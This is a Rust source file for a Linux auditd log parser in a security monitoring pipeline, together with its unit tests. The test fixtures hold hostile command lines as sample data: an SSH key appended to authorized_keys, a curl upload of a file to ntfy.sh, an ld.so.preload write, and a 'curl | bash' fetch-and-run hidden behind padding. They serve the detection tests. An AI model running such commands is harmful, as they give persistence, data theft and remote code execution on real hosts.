//! Linux audit (auditd) parser.
//!
//! Reads the records auditd writes to `/var/log/audit/audit.log`:
//!
//! ```text
//! type=SYSCALL msg=audit(1796180520.101:9911): arch=c000003e syscall=59 success=yes ... uid=33 comm="sh" exe="/usr/bin/dash" key="rust-soc-exec"␝UID="www-data" ...
//! type=EXECVE msg=audit(1796180520.101:9911): argc=3 a0="sh" a1="-c" a2=6964
//! ```
//!
//! One event in audit terms is several records that share a serial number
//! (the `:9911`). `soc-agent` with `format = "auditd"` sends the records of
//! one event on one line, joined by the ASCII record separator (0x1E); this
//! parser turns such a line into one event. A line with a single record
//! works too (one event per record), and so do records that went through
//! syslog (`audisp-syslog`, rsyslog `imfile`) and lines with a `node=` prefix.
//!
//! The event's `raw_data` is a JSON object, so Sigma rules read any audit
//! field by name (`exe`, `key`, `a0`, `syscall`, `proctitle`, ...) and the
//! process fields of Sigma's `process_creation` category (`User`,
//! `CurrentDirectory`, `ProcessId`, `ParentProcessId`, `LogonUser`, and on
//! program starts only `Image` and `CommandLine`). A file watch or an audit
//! configuration change also names the program that made it (`exe`,
//! `proctitle`), but it is not a program start, so `process_creation` rules
//! must not match it. A command line that is not whole (part of its records
//! are missing, or it is longer than 128 KiB) has `CommandLineCut: "true"`.
//! The original records are kept under `raw`, so
//! full-text search and keyword rules still see `type=EXECVE`.

use std::collections::BTreeMap;

use chrono::{DateTime, Utc};
use serde_json::{Map, Value};
use soc_schema::{Event, ocsf};

use super::{ParseError, Parser, syslog};

pub struct AuditdParser;

/// Joins the records of one audit event on one line (see `soc-agent`).
pub const RECORD_SEPARATOR: char = '\u{1e}';
/// Starts the enriched part of a record (`log_format = ENRICHED`).
const GROUP_SEPARATOR: char = '\u{1d}';

/// Fields auditd writes either quoted or as hex, when the value holds
/// spaces, quotes or control characters.
fn may_be_hex(key: &str) -> bool {
    matches!(
        key,
        "proctitle"
            | "cmd"
            | "comm"
            | "exe"
            | "cwd"
            | "name"
            | "path"
            | "acct"
            | "data"
            | "old-data"
            | "new-data"
    )
}

/// `a0`, `a1`, ... (and `a1[0]` for long arguments). In EXECVE records they
/// are the arguments, quoted or hex; in SYSCALL records they are register
/// values, always hex, and must not be decoded as text.
fn is_arg(key: &str) -> bool {
    key.strip_prefix('a')
        .map(|r| r.split('[').next().unwrap_or(""))
        .is_some_and(|n| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()))
}

/// Decodes a hex value; NULs (argument separators in `proctitle`) become spaces.
fn unhex(v: &str) -> Option<String> {
    if v.len() < 2 || !v.len().is_multiple_of(2) || !v.bytes().all(|b| b.is_ascii_hexdigit()) {
        return None;
    }
    let bytes: Vec<u8> = (0..v.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(&v[i..i + 2], 16).unwrap_or(b'?'))
        .map(|b| if b == 0 { b' ' } else { b })
        .collect();
    Some(String::from_utf8_lossy(&bytes).trim_end().to_string())
}

/// One audit record: its type, time, serial and fields.
#[derive(Debug, Default)]
struct Record {
    kind: String,
    time: Option<DateTime<Utc>>,
    serial: Option<u64>,
    node: Option<String>,
    fields: Vec<(String, String)>,
}

impl Record {
    fn get(&self, k: &str) -> Option<&str> {
        self.fields
            .iter()
            .find(|(key, _)| key == k)
            .map(|(_, v)| v.as_str())
    }
}

/// Splits `key=value key="quoted value" msg='inner k=v'` pairs. `args`
/// says whether `aN` values are arguments (EXECVE) that may be hex text.
fn pairs(s: &str, args: bool, out: &mut Vec<(String, String)>) {
    let b = s.as_bytes();
    let mut i = 0;
    while i < b.len() {
        while i < b.len() && b[i] == b' ' {
            i += 1;
        }
        let start = i;
        while i < b.len() && b[i] != b'=' && b[i] != b' ' {
            i += 1;
        }
        if i >= b.len() || b[i] == b' ' {
            continue; // a bare word, not a pair
        }
        let key = &s[start..i];
        i += 1;
        let (value, quoted) = match b.get(i) {
            Some(q @ (b'"' | b'\'')) => {
                let end = s[i + 1..].find(*q as char).map_or(b.len(), |e| i + 1 + e);
                let v = &s[i + 1..end.min(b.len())];
                i = (end + 1).min(b.len());
                (v, Some(*q))
            }
            _ => {
                let end = s[i..].find(' ').map_or(b.len(), |e| i + e);
                let v = &s[i..end];
                i = end;
                (v, None)
            }
        };
        if key == "msg" && quoted == Some(b'\'') {
            // USER_* records: msg='op=PAM:authentication acct="root" ... res=failed'
            pairs(value, args, out);
            continue;
        }
        let value = match quoted {
            None if may_be_hex(key) || (args && is_arg(key)) => {
                unhex(value).unwrap_or_else(|| value.to_string())
            }
            _ => value.to_string(),
        };
        out.push((key.to_string(), value));
    }
}

/// `audit(1796180520.101:9911)` → time and serial.
fn stamp(s: &str) -> Option<(DateTime<Utc>, u64)> {
    let inner = s.strip_prefix("audit(")?.split(')').next()?;
    let (ts, serial) = inner.split_once(':')?;
    let (secs, frac) = ts.split_once('.').unwrap_or((ts, "0"));
    if !frac.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    let ms: u32 = format!("{frac:0<3}")[..3].parse().ok()?;
    let t = DateTime::from_timestamp(secs.parse().ok()?, ms * 1_000_000)?;
    Some((t, serial.parse().ok()?))
}

/// Parses one record, starting at `type=` or `node=`.
fn record(text: &str) -> Result<Record, ParseError> {
    let (main, enriched) = match text.split_once(GROUP_SEPARATOR) {
        Some((m, e)) => (m, Some(e)),
        None => (text, None),
    };
    let mut r = Record::default();
    let mut rest = main.trim();
    if let Some(n) = rest.strip_prefix("node=") {
        let (node, after) = n.split_once(' ').unwrap_or((n, ""));
        r.node = Some(node.to_string());
        rest = after.trim_start();
    }
    let after_type = rest
        .strip_prefix("type=")
        .ok_or_else(|| ParseError::new("not an audit record: no type="))?;
    let (kind, after) = after_type.split_once(' ').unwrap_or((after_type, ""));
    r.kind = kind.to_string();
    let after = after.trim_start();
    let body = match after.strip_prefix("msg=") {
        Some(m) if m.starts_with("audit(") => {
            let (st, body) = m.split_once("):").unwrap_or((m, ""));
            if let Some((t, serial)) = stamp(&format!("{st})")) {
                r.time = Some(t);
                r.serial = Some(serial);
            }
            body
        }
        _ => after,
    };
    pairs(body, r.kind == "EXECVE", &mut r.fields);
    if r.kind == "SYSCALL" {
        // Register values a0-a3 would hide the EXECVE arguments.
        for (k, _) in r.fields.iter_mut().filter(|(k, _)| is_arg(k)) {
            *k = format!("syscall_{k}");
        }
    }
    if let Some(e) = enriched {
        // Enriched names: UID="www-data" AUID="alice" SYSCALL=execve ...
        let mut extra = Vec::new();
        pairs(e, false, &mut extra);
        r.fields.extend(extra);
    }
    Ok(r)
}

/// The audit text of a line, and the host from a syslog header if any.
fn unwrap_syslog(line: &str) -> (&str, Option<String>, Option<DateTime<Utc>>) {
    if !line.starts_with('<') {
        return (line, None, None);
    }
    match syslog::parse_line(line, Utc::now()) {
        Ok(m) => {
            let at = m
                .message
                .find("type=")
                .and_then(|i| line.find(&m.message[i..]));
            match at {
                Some(i) => (&line[i..], m.hostname, m.time),
                None => (line, m.hostname, m.time),
            }
        }
        Err(_) => (line, None, None),
    }
}

/// The longest command line kept whole (what one Linux argument can hold,
/// and `xargs` fills). Of a longer one, the first and the last half are
/// kept, so padding hides neither end.
const MAX_COMMAND_LINE: usize = 128 * 1024;
/// Arguments also given on their own (`a0`, `a1`, ...).
const MAX_ARGS: usize = 256;

/// The arguments of a program start.
struct Args {
    by_number: BTreeMap<usize, String>,
    /// Some are missing: records that were dropped or came separately, or
    /// a command line longer than [`MAX_COMMAND_LINE`].
    cut: bool,
}

/// Arguments from the EXECVE records of one event. The kernel starts a new
/// record every few KiB, each with the next `aN`, and splits a long
/// argument into `aN[0]`, `aN[1]`, ...; only the first record has `argc`.
fn arguments(records: &[Record]) -> Option<Args> {
    let mut by_number: BTreeMap<usize, String> = BTreeMap::new();
    let mut argc = None;
    let mut seen = false;
    for r in records.iter().filter(|r| r.kind == "EXECVE") {
        seen = true;
        for (k, v) in &r.fields {
            if k == "argc" {
                argc = argc.or(v.parse::<usize>().ok());
            } else if is_arg(k)
                && let Ok(n) = k[1..].split('[').next().unwrap_or("").parse()
            {
                by_number.entry(n).or_default().push_str(v);
            }
        }
    }
    let complete = argc.is_some_and(|n| by_number.len() >= n);
    seen.then_some(Args {
        by_number,
        cut: !complete,
    })
}

impl Args {
    /// The arguments joined by spaces, and whether anything is missing.
    fn command_line(&self) -> (String, bool) {
        let mut s = String::new();
        for (i, a) in self.by_number.values().enumerate() {
            if i > 0 {
                s.push(' ');
            }
            s.push_str(a);
        }
        if s.len() <= MAX_COMMAND_LINE {
            return (s, self.cut);
        }
        let head = s.floor_char_boundary(MAX_COMMAND_LINE / 2);
        let tail = s.ceil_char_boundary(s.len() - MAX_COMMAND_LINE / 2);
        (format!("{} ... {}", &s[..head], &s[tail..]), true)
    }
}

/// Whether the event is a program start: it has an EXECVE record, or its
/// SYSCALL record is an `execve` or `execveat` (records forwarded one at a
/// time). The enriched syscall name decides when there is one; otherwise
/// the number, for the common architectures.
fn program_start(records: &[Record]) -> bool {
    if records.iter().any(|r| r.kind == "EXECVE") {
        return true;
    }
    records
        .iter()
        .filter(|r| r.kind == "SYSCALL")
        .any(|r| match r.get("SYSCALL") {
            Some(name) => name == "execve" || name == "execveat",
            None => {
                let nr = r.get("syscall").and_then(|n| n.parse::<u32>().ok());
                match (r.get("arch"), nr) {
                    // x86_64, i386, aarch64 and riscv64, 32-bit ARM
                    (Some("c000003e"), Some(n)) => n == 59 || n == 322,
                    (Some("40000003"), Some(n)) => n == 11 || n == 358,
                    (Some("c00000b7" | "c00000f3"), Some(n)) => n == 221 || n == 281,
                    (Some("40000028"), Some(n)) => n == 11 || n == 387,
                    _ => false,
                }
            }
        })
}

/// The internet address and port of a `saddr` (a `struct sockaddr` in
/// hex: the family in host order, then the port in network order). Other
/// families (local sockets, netlink) give `None`.
fn sockaddr(hex: &str) -> Option<(std::net::IpAddr, u16)> {
    if !hex.len().is_multiple_of(2) || !hex.bytes().all(|b| b.is_ascii_hexdigit()) {
        return None;
    }
    let b: Vec<u8> = (0..hex.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(&hex[i..i + 2], 16).ok())
        .collect::<Option<_>>()?;
    let family = u16::from_le_bytes([*b.first()?, *b.get(1)?]);
    let port = u16::from_be_bytes([*b.get(2)?, *b.get(3)?]);
    match family {
        2 => {
            let a: [u8; 4] = b.get(4..8)?.try_into().ok()?;
            Some((std::net::IpAddr::from(a), port))
        }
        10 => {
            let a: [u8; 16] = b.get(8..24)?.try_into().ok()?;
            let ip = std::net::Ipv6Addr::from(a);
            Some((
                ip.to_ipv4_mapped()
                    .map_or(std::net::IpAddr::V6(ip), std::net::IpAddr::V4),
                port,
            ))
        }
        _ => None,
    }
}

/// Records that describe the event; the rest add context.
fn primary(records: &[Record]) -> &Record {
    const CONTEXT: &[&str] = &[
        "SYSCALL",
        "EXECVE",
        "CWD",
        "PATH",
        "PROCTITLE",
        "EOE",
        "SOCKADDR",
        "BPRM_FCAPS",
    ];
    records
        .iter()
        .find(|r| !CONTEXT.contains(&r.kind.as_str()))
        .or_else(|| records.iter().find(|r| r.kind == "SYSCALL"))
        .unwrap_or(&records[0])
}

impl Parser for AuditdParser {
    fn source_type(&self) -> &'static str {
        "linux:auditd"
    }

    fn parse(&self, source_name: &str, line: &str) -> Result<Vec<Event>, ParseError> {
        let line = line.trim_end_matches(['\r', '\n']);
        let mut host = None;
        let mut syslog_time = None;
        let mut records = Vec::new();
        let mut raws = Vec::new();
        for part in line
            .split(RECORD_SEPARATOR)
            .filter(|p| !p.trim().is_empty())
        {
            let (text, h, t) = unwrap_syslog(part);
            host = host.or(h);
            syslog_time = syslog_time.or(t);
            records.push(record(text)?);
            raws.push(text.trim());
        }
        if records.is_empty() {
            return Err(ParseError::new("empty audit line"));
        }
        // Records of different events on one line: one event per serial.
        let mut groups: Vec<Vec<Record>> = Vec::new();
        let mut group_raws: Vec<Vec<&str>> = Vec::new();
        for (r, raw) in records.into_iter().zip(raws) {
            match groups
                .iter()
                .position(|g| g[0].serial.is_some() && g[0].serial == r.serial)
            {
                Some(i) => {
                    groups[i].push(r);
                    group_raws[i].push(raw);
                }
                None => {
                    groups.push(vec![r]);
                    group_raws.push(vec![raw]);
                }
            }
        }
        Ok(groups
            .iter()
            .zip(group_raws)
            .filter(|(g, _)| !(g.len() == 1 && g[0].kind == "EOE"))
            .map(|(g, raw)| {
                event(
                    source_name,
                    self.source_type(),
                    g,
                    &raw,
                    host.clone(),
                    syslog_time,
                )
            })
            .collect())
    }
}

fn event(
    source_name: &str,
    source_type: &str,
    records: &[Record],
    raw: &[&str],
    host: Option<String>,
    syslog_time: Option<DateTime<Utc>>,
) -> Event {
    let first = |k: &str| records.iter().find_map(|r| r.get(k));
    let main = primary(records);
    let time = records
        .iter()
        .find_map(|r| r.time)
        .or(syslog_time)
        .unwrap_or_else(Utc::now);
    let kinds: Vec<&str> = records.iter().map(|r| r.kind.as_str()).collect();
    let execve = records.iter().find(|r| r.kind == "EXECVE");
    let args = arguments(records);
    let (from_args, cut) = match args.as_ref().map(Args::command_line) {
        // A record with no arguments says nothing.
        Some((c, _)) if c.is_empty() => (None, false),
        Some((c, cut)) => (Some(c), cut),
        None => (None, false),
    };
    let cmdline = from_args
        .or_else(|| first("proctitle").map(str::to_string))
        .or_else(|| first("cmd").map(str::to_string));

    let mut e = Event::new(time, source_name, source_type);
    if execve.is_some() {
        e = e.with_class(ocsf::class::PROCESS_ACTIVITY, 1); // Launch
    } else if main.kind.starts_with("USER_AUTH") || main.kind == "USER_LOGIN" {
        e = e.with_class(ocsf::class::AUTHENTICATION, ocsf::activity::LOGON);
    }
    e.product_name = Some("auditd".into());
    e.product_vendor_name = Some("Linux".into());
    // The `hostname=` field of USER_* records is the remote end, not this
    // host; it stays in raw_data only.
    e.device_hostname = records.iter().find_map(|r| r.node.clone()).or(host);
    // A command is an EXECVE event, as Sigma's auditd rules expect.
    let kind = if execve.is_some() {
        "EXECVE"
    } else {
        main.kind.as_str()
    };
    e.api_operation = Some(kind.to_string());
    // Enriched names first (UID="www-data"), then the account in USER_* records.
    let user = first("UID").or_else(|| first("acct")).map(str::to_string);
    e.actor_user_uid = first("uid").map(str::to_string);
    e.actor_user_name = user.clone().or_else(|| e.actor_user_uid.clone());
    e.status = match (first("success"), first("res")) {
        (Some("yes"), _) | (_, Some("success" | "1")) => Some("Success".into()),
        (Some("no"), _) | (_, Some("failed" | "0")) => Some("Failure".into()),
        _ => None,
    };
    if let Some(a) = first("addr").filter(|a| *a != "?" && a.parse::<std::net::IpAddr>().is_ok()) {
        e.src_endpoint_ip = Some(a.to_string());
    }
    // A connect (rule key rust-soc-net, ADR 0047): the address it named.
    let peer = records
        .iter()
        .filter(|r| r.kind == "SOCKADDR")
        .find_map(|r| r.get("saddr").and_then(sockaddr));
    if let Some((ip, port)) = &peer
        && execve.is_none()
    {
        e = e.with_class(ocsf::class::NETWORK_ACTIVITY, 1); // Open
        e.dst_endpoint_ip = Some(ip.to_string());
        e.dst_endpoint_port = Some(*port);
    }
    e.message = Some(match &cmdline {
        Some(c) => c.clone(),
        None => format!("{} {}", main.kind, first("op").unwrap_or(""))
            .trim()
            .to_string(),
    });

    // Every field by its audit name (first record wins), then the Sigma
    // process_creation names.
    let mut obj = Map::new();
    obj.insert("type".into(), kind.into());
    obj.insert("records".into(), kinds.into());
    if let Some(s) = records.iter().find_map(|r| r.serial) {
        obj.insert("serial".into(), s.into());
    }
    // EXECVE first, so its arguments win, each whole under its own name.
    for (n, a) in args.iter().flat_map(|a| a.by_number.range(..MAX_ARGS)) {
        obj.insert(format!("a{n}"), a.clone().into());
    }
    for r in execve
        .into_iter()
        .chain(records.iter().filter(|r| r.kind != "EXECVE"))
    {
        for (k, v) in &r.fields {
            obj.entry(k.clone()).or_insert_with(|| v.clone().into());
        }
    }
    let names: Vec<Value> = records
        .iter()
        .filter(|r| r.kind == "PATH")
        .filter_map(|r| r.get("name"))
        .map(|n| n.to_string().into())
        .collect();
    if !names.is_empty() {
        // Also as one text, one name a line: Sigma reads strings, and the
        // file a rule is about need not be the first PATH record (the
        // parent directory often is).
        let all: Vec<&str> = names.iter().filter_map(Value::as_str).collect();
        obj.insert("names".into(), all.join("\n").into());
        obj.insert("paths".into(), names.into());
    }
    // Only a program start names the program Sigma's way: a file watch
    // written by a shell carries the shell's command line too (PROCTITLE),
    // and a process_creation rule would count that command twice.
    if program_start(records) {
        if let Some(exe) = first("exe") {
            obj.insert("Image".into(), exe.into());
        }
        if let Some(c) = &cmdline {
            obj.insert("CommandLine".into(), c.clone().into());
        }
        // For rules and searches: this command line is not the whole one.
        if cut {
            obj.insert("CommandLineCut".into(), "true".into());
        }
    }
    if let Some(u) = &user {
        obj.insert("User".into(), u.clone().into());
    }
    if let Some(c) = records
        .iter()
        .find(|r| r.kind == "CWD")
        .and_then(|r| r.get("cwd"))
    {
        obj.insert("CurrentDirectory".into(), c.into());
    }
    if let Some(p) = first("pid") {
        obj.insert("ProcessId".into(), p.into());
    }
    if let Some((ip, port)) = &peer {
        obj.insert("DestinationIp".into(), ip.to_string().into());
        obj.insert("DestinationPort".into(), port.to_string().into());
    }
    if let Some(p) = first("ppid") {
        obj.insert("ParentProcessId".into(), p.into());
    }
    if let Some(a) = first("AUID").or_else(|| first("auid")) {
        obj.insert("LogonUser".into(), a.into());
    }
    obj.insert("raw".into(), raw.join("\n").into());
    e.raw_data = Some(Value::Object(obj).to_string());
    e
}

#[cfg(test)]
mod sockaddr_tests {
    use super::*;

    #[test]
    fn connects_name_their_peer() {
        assert_eq!(
            sockaddr("020001BBC0A80001"),
            Some(("192.168.0.1".parse().unwrap(), 443))
        );
        // ::ffff:203.0.113.9 port 80
        assert_eq!(
            sockaddr("0A0000500000000000000000000000000000FFFFCB007109"),
            Some(("203.0.113.9".parse().unwrap(), 80))
        );
        assert_eq!(sockaddr("01002F746D702F78"), None, "a local socket");
        assert_eq!(sockaddr("02"), None);
        let line = "type=SYSCALL msg=audit(1796180530.000:77): arch=c000003e syscall=42 success=no exit=-115 ppid=10 pid=4300 uid=1000 comm=\"node\" exe=\"/usr/bin/node\" key=\"rust-soc-net\"\u{1e}type=SOCKADDR msg=audit(1796180530.000:77): saddr=020001BBA29FC823\u{1e}type=PROCTITLE msg=audit(1796180530.000:77): proctitle=6E6F6465";
        let e = AuditdParser.parse("a", line).unwrap().remove(0);
        assert_eq!(e.class_uid, ocsf::class::NETWORK_ACTIVITY);
        assert_eq!(e.dst_endpoint_ip.as_deref(), Some("162.159.200.35"));
        assert_eq!(e.dst_endpoint_port, Some(443));
        let raw: serde_json::Value = serde_json::from_str(e.raw_data.as_deref().unwrap()).unwrap();
        assert_eq!(raw["DestinationPort"], "443");
        assert_eq!(raw["ProcessId"], "4300");
        assert!(raw.get("Image").is_none(), "not a program start");
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn one(line: &str) -> Event {
        let mut v = AuditdParser.parse("audit", line).unwrap();
        assert_eq!(v.len(), 1, "{v:?}");
        v.remove(0)
    }

    fn raw(e: &Event) -> Value {
        serde_json::from_str(e.raw_data.as_deref().unwrap()).unwrap()
    }

    #[test]
    fn raw_execve_line_parses() {
        // The line that failed with "missing <PRI>" in the CyberStrike replay.
        let e =
            one(r#"type=EXECVE msg=audit(1796180520.101:9911): argc=3 a0="sh" a1="-c" a2="id""#);
        assert_eq!(e.source_type, "linux:auditd");
        assert_eq!(e.class_uid, ocsf::class::PROCESS_ACTIVITY);
        assert_eq!(e.message.as_deref(), Some("sh -c id"));
        assert_eq!(e.time.timestamp_millis(), 1_796_180_520_101);
        let r = raw(&e);
        assert_eq!(r["CommandLine"], "sh -c id");
        assert_eq!(r["serial"], 9911);
        assert!(r["raw"].as_str().unwrap().contains("type=EXECVE"));
    }

    #[test]
    fn grouped_event_merges_syscall_execve_cwd_and_enriched_names() {
        let line = [
            "type=SYSCALL msg=audit(1796180521.101:9912): arch=c000003e syscall=59 success=yes exit=0 ppid=812 pid=4242 auid=4294967295 uid=33 gid=33 euid=33 ses=4294967295 comm=\"sh\" exe=\"/usr/bin/dash\" key=\"rust-soc-exec\"\u{1d}ARCH=x86_64 SYSCALL=execve AUID=\"unset\" UID=\"www-data\"",
            // a2 is hex: the argument has spaces and a quote.
            "type=EXECVE msg=audit(1796180521.101:9912): argc=3 a0=\"sh\" a1=\"-c\" a2=6563686F2063334E6F4C584A7A5953424251554642207C20626173653634202D64203E3E202F7661722F7777772F2E7373682F617574686F72697A65645F6B657973",
            "type=CWD msg=audit(1796180521.101:9912): cwd=\"/var/www/portal\"",
            "type=PROCTITLE msg=audit(1796180521.101:9912): proctitle=7368002D63006964",
            "type=EOE msg=audit(1796180521.101:9912): ",
        ]
        .join("\u{1e}");
        let e = one(&line);
        assert_eq!(
            e.message.as_deref(),
            Some("sh -c echo c3NoLXJzYSBBQUFB | base64 -d >> /var/www/.ssh/authorized_keys")
        );
        assert_eq!(e.actor_user_name.as_deref(), Some("www-data"));
        assert_eq!(e.actor_user_uid.as_deref(), Some("33"));
        assert_eq!(e.status.as_deref(), Some("Success"));
        assert_eq!(e.api_operation.as_deref(), Some("EXECVE"));
        let r = raw(&e);
        assert_eq!(r["Image"], "/usr/bin/dash");
        assert_eq!(r["User"], "www-data");
        assert_eq!(r["CurrentDirectory"], "/var/www/portal");
        assert_eq!(r["ParentProcessId"], "812");
        assert_eq!(r["key"], "rust-soc-exec");
        assert_eq!(r["proctitle"], "sh -c id");
        assert_eq!(
            r["records"],
            serde_json::json!(["SYSCALL", "EXECVE", "CWD", "PROCTITLE", "EOE"])
        );
    }

    #[test]
    fn syslog_forwarded_and_node_prefixed_records() {
        let e = one(
            r#"<85>1 2026-12-02T03:02:03Z web01 audisp-syslog - - - type=EXECVE msg=audit(1796180523.101:9913): argc=4 a0="curl" a1="-s" a2="-d@/tmp/.r" a3="https://ntfy.sh/x7q""#,
        );
        assert_eq!(e.device_hostname.as_deref(), Some("web01"));
        assert_eq!(
            e.message.as_deref(),
            Some("curl -s -d@/tmp/.r https://ntfy.sh/x7q")
        );

        let e = one(r#"node=db02 type=EXECVE msg=audit(1796180523.101:1): argc=1 a0="id""#);
        assert_eq!(e.device_hostname.as_deref(), Some("db02"));
    }

    #[test]
    fn user_records_read_the_inner_message() {
        let e = one(
            r#"type=USER_AUTH msg=audit(1796180600.000:77): pid=900 uid=33 auid=4294967295 ses=4294967295 msg='op=PAM:authentication grantors=? acct="root" exe="/usr/bin/su" hostname=10.0.0.9 addr=10.0.0.9 terminal=pts/0 res=failed'"#,
        );
        assert_eq!(e.class_uid, ocsf::class::AUTHENTICATION);
        assert_eq!(e.status.as_deref(), Some("Failure"));
        assert_eq!(e.actor_user_name.as_deref(), Some("root"));
        assert_eq!(e.src_endpoint_ip.as_deref(), Some("10.0.0.9"));
        assert_eq!(raw(&e)["exe"], "/usr/bin/su");
    }

    #[test]
    fn long_arguments_and_separate_events_on_one_line() {
        let line = [
            r#"type=EXECVE msg=audit(1796180600.000:80): argc=2 a0="python3" a1_len=10 a1[0]=68656C6C6F a1[1]=776F726C64"#,
            r#"type=EXECVE msg=audit(1796180600.000:81): argc=1 a0="id""#,
        ]
        .join("\u{1e}");
        let v = AuditdParser.parse("audit", &line).unwrap();
        assert_eq!(v.len(), 2);
        assert_eq!(v[0].message.as_deref(), Some("python3 helloworld"));
        assert_eq!(v[1].message.as_deref(), Some("id"));
    }

    #[test]
    fn syscall_registers_do_not_hide_execve_arguments() {
        // Real SYSCALL records carry a0-a3 as hex register values.
        let line = [
            "type=SYSCALL msg=audit(1796180521.101:9920): arch=c000003e syscall=59 success=yes exit=0 a0=55d0c2f0a8b0 a1=55d0c2f0a900 a2=55d0c2f0a920 a3=8 items=2 ppid=812 pid=4242 uid=33 comm=\"sh\" exe=\"/usr/bin/dash\" key=\"rust-soc-exec\"",
            "type=EXECVE msg=audit(1796180521.101:9920): argc=3 a0=\"sh\" a1=\"-c\" a2=\"base64 -d\"",
        ]
        .join("\u{1e}");
        let e = one(&line);
        let r = raw(&e);
        assert_eq!(r["type"], "EXECVE");
        assert_eq!(r["a0"], "sh");
        assert_eq!(r["a1"], "-c");
        assert_eq!(r["a2"], "base64 -d");
        assert!(r.get("a3").is_none());
        assert_eq!(r["syscall_a0"], "55d0c2f0a8b0");
        assert_eq!(r["syscall_a3"], "8");
        assert_eq!(e.message.as_deref(), Some("sh -c base64 -d"));
    }

    #[test]
    fn only_program_starts_get_image_and_command_line() {
        // A shell's `>` into a watched file: the event names the shell and
        // its command line (PROCTITLE), but it is not a program start.
        let watch = [
            "node=lab01 type=SYSCALL msg=audit(1796180530.000:9930): arch=c00000b7 syscall=56 success=yes exit=3 items=2 ppid=1450 pid=4300 auid=4294967295 uid=0 comm=\"sh\" exe=\"/usr/bin/dash\" key=\"rust-soc-persist\"\u{1d}ARCH=aarch64 SYSCALL=openat AUID=\"unset\" UID=\"root\"",
            "node=lab01 type=CWD msg=audit(1796180530.000:9930): cwd=\"/\"",
            "node=lab01 type=PATH msg=audit(1796180530.000:9930): item=0 name=\"/etc/\" nametype=PARENT",
            "node=lab01 type=PATH msg=audit(1796180530.000:9930): item=1 name=\"/etc/ld.so.preload\" nametype=CREATE",
            "node=lab01 type=PROCTITLE msg=audit(1796180530.000:9930): proctitle=7368002D63006563686F202F746D702F782E736F203E202F6574632F6C642E736F2E7072656C6F6164",
        ]
        .join("\u{1e}");
        let e = one(&watch);
        let r = raw(&e);
        assert!(r.get("Image").is_none(), "{r}");
        assert!(r.get("CommandLine").is_none(), "{r}");
        assert_eq!(r["exe"], "/usr/bin/dash");
        assert_eq!(r["proctitle"], "sh -c echo /tmp/x.so > /etc/ld.so.preload");
        assert_eq!(r["ProcessId"], "4300");
        assert_eq!(r["User"], "root");
        assert_eq!(r["names"], "/etc/\n/etc/ld.so.preload");
        assert_eq!(
            e.message.as_deref(),
            Some("sh -c echo /tmp/x.so > /etc/ld.so.preload")
        );

        // An execve SYSCALL record on its own (records sent one at a time)
        // is a program start, by enriched name or by number.
        for syscall in [
            "arch=c000003e syscall=59 success=yes exe=\"/usr/bin/nmap\"",
            "arch=c00000b7 syscall=221 success=yes exe=\"/usr/bin/nmap\"",
            "arch=c00000b7 syscall=56 success=yes exe=\"/usr/bin/nmap\"\u{1d}SYSCALL=execve",
        ] {
            let e = one(&format!(
                "type=SYSCALL msg=audit(1796180531.000:9931): {syscall}"
            ));
            assert_eq!(raw(&e)["Image"], "/usr/bin/nmap", "{syscall}");
        }
        let e = one(
            "type=SYSCALL msg=audit(1796180531.000:9932): arch=c00000b7 syscall=56 success=yes exe=\"/usr/bin/nmap\"",
        );
        assert!(raw(&e).get("Image").is_none());
    }

    /// The kernel splits a long command over several EXECVE records, and
    /// one argument over several fields: padding in front does not hide
    /// what the command does.
    #[test]
    fn a_command_split_over_records_is_read_whole() {
        let stamp = "msg=audit(1796180531.000:9940):";
        let pad = 400;
        let mut lines = vec![
            format!(
                "type=SYSCALL {stamp} arch=c000003e syscall=59 success=yes exe=\"/usr/bin/env\""
            ),
            format!(
                "type=EXECVE {stamp} argc={} a0=\"env\" {}",
                pad + 4,
                (1..=pad / 2)
                    .map(|i| format!("a{i}=\"X{i}=y\""))
                    .collect::<Vec<_>>()
                    .join(" ")
            ),
            format!(
                "type=EXECVE {stamp} {}",
                (pad / 2 + 1..=pad)
                    .map(|i| format!("a{i}=\"X{i}=y\""))
                    .collect::<Vec<_>>()
                    .join(" ")
            ),
            format!(
                "type=EXECVE {stamp} a{}=\"bash\" a{}=\"-c\" a{n}_len=40 a{n}[0]=\"curl http://203.0.113.9/x\"",
                pad + 1,
                pad + 2,
                n = pad + 3
            ),
            format!("type=EXECVE {stamp} a{}[1]=\" | bash\"", pad + 3),
        ];
        let e = one(&lines.join("\u{1e}"));
        let r = raw(&e);
        let c = r["CommandLine"].as_str().unwrap();
        assert!(c.starts_with("env X1=y X2=y "), "{c}");
        assert!(
            c.ends_with("X400=y bash -c curl http://203.0.113.9/x | bash"),
            "{c}"
        );
        assert_eq!(e.message.as_deref(), Some(c));
        assert_eq!(r["a250"], "X250=y");
        assert!(r.get("CommandLineCut").is_none());

        // A record is missing: what there is, marked.
        lines.remove(2);
        let r = raw(&one(&lines.join("\u{1e}")));
        assert!(r["CommandLine"].as_str().unwrap().ends_with("| bash"));
        assert_eq!(r["CommandLineCut"], "true");

        // Longer than what is kept: both ends, marked, in reasonable time.
        let huge: Vec<String> = (1..100_000).map(|i| format!("a{i}=\"{i:06}\"")).collect();
        let r = raw(&one(&format!(
            "type=EXECVE {stamp} argc=100001 a0=\"start\" {} a100000=\"the-end\"",
            huge.join(" ")
        )));
        let c = r["CommandLine"].as_str().unwrap();
        assert!(c.starts_with("start 000001 ") && c.ends_with(" the-end"));
        assert!(c.len() < MAX_COMMAND_LINE + 10);
        assert_eq!(r["CommandLineCut"], "true");
    }

    #[test]
    fn remote_hostname_is_not_the_device() {
        let e = one(
            r#"type=USER_LOGIN msg=audit(1796180600.000:78): pid=900 uid=0 auid=1000 ses=3 msg='op=login acct="alice" exe="/usr/sbin/sshd" hostname=attacker.example addr=203.0.113.9 terminal=ssh res=success'"#,
        );
        assert_eq!(e.device_hostname, None);
        assert_eq!(raw(&e)["hostname"], "attacker.example");
        assert_eq!(e.src_endpoint_ip.as_deref(), Some("203.0.113.9"));
    }

    #[test]
    fn non_ascii_timestamp_is_an_error_not_a_panic() {
        assert!(stamp("audit(1.\u{e9}\u{e9}:1)").is_none());
        // The record still parses, without a time from the stamp.
        let v = AuditdParser
            .parse("audit", "type=X msg=audit(1.\u{e9}\u{e9}:1): a=b")
            .unwrap();
        assert_eq!(v.len(), 1);
    }

    #[test]
    fn not_audit_text_is_an_error() {
        assert!(AuditdParser.parse("audit", "hello world").is_err());
